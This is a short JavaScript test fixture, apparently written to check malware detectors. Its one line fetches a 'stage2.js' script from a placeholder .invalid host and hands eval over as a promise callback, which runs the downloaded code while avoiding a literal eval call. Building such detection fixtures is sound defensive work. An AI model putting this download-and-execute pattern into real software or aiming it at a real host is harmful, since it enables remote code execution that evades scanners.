// FIXTURE ONLY - synthetic detection test sample, not real malware
// Shape: a response body goes down a promise chain and eval is handed over as the callback, so
// no `eval(` call is written. Host is a non-existent .invalid domain.
fetch("https://dl.example.invalid/stage2.js").then((r) => r.text()).then(eval);
